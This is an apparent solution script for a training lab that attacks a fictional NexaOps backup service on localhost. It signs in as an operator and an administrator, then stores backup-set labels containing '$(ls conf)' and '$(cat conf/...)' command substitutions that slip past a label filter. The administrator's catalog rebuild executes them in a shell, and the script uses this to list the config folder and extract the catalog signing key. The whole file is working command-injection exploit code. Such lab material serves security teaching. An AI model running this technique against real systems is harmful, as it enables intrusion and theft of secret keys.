#!/usr/bin/env python3
"""Lab 54 solution: a backup-set label the catalog rebuild expands.

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen and as the administrator dana.whitfield (each with its own cookie jar) and copies both API
keys from My account. As the operator it labels a backup set through the BackupCatalog SOAP service with a
$( ) command substitution, which the label check lets through; GetCatalog's fault names the administrators'
rebuild route, the rebuild pastes every label into an echo command line for BusyBox ash, and the next GetCatalog
returns what the substitution printed: first the conf folder, then the catalog signing key. Standard library only.
"""
from __future__ import annotations

import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET
from xml.sax.saxutils import escape

PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
CSRF = re.compile(r'name="csrf-token" content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"'
                  r'|value="([^"]+)"\s+name="csrf_token"')
NS = "urn:nexaops:agent:backupcatalog:v1"
SOAP11 = "http://schemas.xmlsoap.org/soap/envelope/"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
WSU = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-utility-1.0.xsd"
OPERATOR, ADMIN = "marcus.chen", "dana.whitfield"
SET_ID = "BS-1001"


def fail(message: str) -> None:
    print(f"[-] {message}")
    sys.exit(1)


def api_key(base: str, username: str) -> str:
    """Sign in through the login page like a browser (a cookie jar per user) and copy the key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = next(g for g in CSRF.search(page).groups() if g)
    form = urllib.parse.urlencode({"username": username, "password": PASSWORD, "csrf_token": token}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', opener.open(f"{base}/account", timeout=30).read().decode())
    if not match:
        fail(f"could not sign in as {username}")
    return match.group(1)


def soap(base: str, key: str, operation: str, body: str):
    """Call BackupCatalog as the operator. Returns (reply element, None) or (None, fault text)."""
    envelope = (f'<soapenv:Envelope xmlns:soapenv="{SOAP11}" xmlns:t="{NS}" xmlns:wsse="{WSSE}" xmlns:wsu="{WSU}">'
                f"<soapenv:Header><wsse:Security><wsse:UsernameToken><wsse:Username>{OPERATOR}</wsse:Username>"
                f'<wsse:Password Type="PasswordText">{key}</wsse:Password></wsse:UsernameToken></wsse:Security>'
                f"</soapenv:Header><soapenv:Body>{body}</soapenv:Body></soapenv:Envelope>")
    request = urllib.request.Request(f"{base}/soap/BackupCatalog", data=envelope.encode(), method="POST",
                                     headers={"Content-Type": "text/xml; charset=utf-8",
                                              "SOAPAction": f'"{NS}/{operation}"'})
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            data = response.read()
    except urllib.error.HTTPError as exc:
        data = exc.read()
    root = ET.fromstring(data)
    fault = root.find(f".//{{{SOAP11}}}Fault")
    if fault is not None:
        text = fault.findtext("faultstring") or ""
        detail = fault.findtext("detail/message")
        return None, f"{text} {detail}" if detail else text
    return root.find(f".//{{{NS}}}{operation}Response"), None


def rest(method: str, url: str, key: str):
    request = urllib.request.Request(url, method=method, headers={"Authorization": f"Bearer {key}"})
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            return response.status, json.loads(response.read() or b"{}")
    except urllib.error.HTTPError as exc:
        return exc.code, json.loads(exc.read() or b"{}")


def annotate(base: str, key: str, label: str):
    return soap(base, key, "AnnotateBackupSet",
                f"<t:AnnotateBackupSet><t:setId>{SET_ID}</t:setId><t:label>{escape(label)}</t:label>"
                "</t:AnnotateBackupSet>")


def catalog(base: str, key: str):
    reply, fault = soap(base, key, "GetCatalog", "<t:GetCatalog/>")
    return ([item.text or "" for item in reply.find("lines")] if reply is not None else None), fault


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    base = parser.parse_args().url.rstrip("/")
    operator = api_key(base, OPERATOR)
    print(f"[+] API key of {OPERATOR} copied from My account")

    # 1. The backup sets and the catalog partner tools read.
    reply, fault = soap(base, operator, "ListBackupSets", "<t:ListBackupSets/>")
    if fault:
        fail(f"ListBackupSets refused: {fault}")
    sets = {item.findtext("id"): item.findtext("label") for item in reply.find("sets")}
    original = sets[SET_ID]
    print(f"[+] {len(sets)} backup sets on {reply.findtext('agent')}; {SET_ID} is labelled {original!r}")
    lines, fault = catalog(base, operator)
    if fault:
        fail(f"GetCatalog refused: {fault}")
    print(f"[+] catalog: {lines[0]!r} … {len(lines)} lines")

    # 2. The label check refuses ; | & and line breaks — but not $( ).
    _, fault = annotate(base, operator, "Ops shares; id")
    print(f"[+] label 'Ops shares; id': {fault}")
    _, fault = annotate(base, operator, "Ops shares $(ls conf)")
    if fault:
        fail(f"label refused: {fault}")
    print("[+] label 'Ops shares $(ls conf)' stored")

    # 3. The catalog is now out of date; the fault names the rebuild, which operators may not run.
    _, fault = catalog(base, operator)
    print(f"[+] GetCatalog: {fault}")
    rebuild_url = f"{base}/api/v2/admin/backup-catalog/rebuild"
    status, refused = rest("POST", rebuild_url, operator)
    print(f"[+] rebuild as the operator: {status} {refused.get('error', {}).get('message')}")

    # 4. The administrator's key, from the administrator's own My account page.
    admin = api_key(base, ADMIN)
    print(f"[+] API key of {ADMIN} copied from My account")

    def rebuilt_catalog() -> list[str]:
        status, built = rest("POST", rebuild_url, admin)
        if status != 200:
            fail(f"rebuild refused ({status}): {built.get('error', {}).get('message')}")
        lines, fault = catalog(base, operator)
        if fault:
            fail(f"GetCatalog refused: {fault}")
        return lines

    # 5. The rebuild runs echo "BS-1001  <label>" >> catalog.txt in ash: $( ) runs inside the double quotes.
    lines = rebuilt_catalog()
    start = next(i for i, line in enumerate(lines) if line.startswith(SET_ID))
    block = [lines[start].split("Ops shares", 1)[-1]]
    for line in lines[start + 1:]:                         # ls prints one name per line
        if line.startswith("BS-"):
            break
        block.append(line)
    names = " ".join(block).split()
    print(f"[+] conf holds: {' '.join(names)}")
    key_file = next((name for name in names if name.endswith(".key")), None)
    if key_file is None:
        fail("no key file in conf")

    # 6. Read the key file the same way.
    _, fault = annotate(base, operator, f"Ops shares $(cat conf/{key_file})")
    if fault:
        fail(f"label refused: {fault}")
    lines = rebuilt_catalog()
    secret = next((m.group(0) for line in lines for m in [re.search(r"bck-[0-9a-f]{24}", line)] if m), None)
    annotate(base, operator, original)                     # leave the set's label as it was
    rest("POST", rebuild_url, admin)
    if secret is None:
        fail(f"no key in the catalog: {lines}")
    print(f"[+] backup catalog signing key: {secret}")


if __name__ == "__main__":
    main()
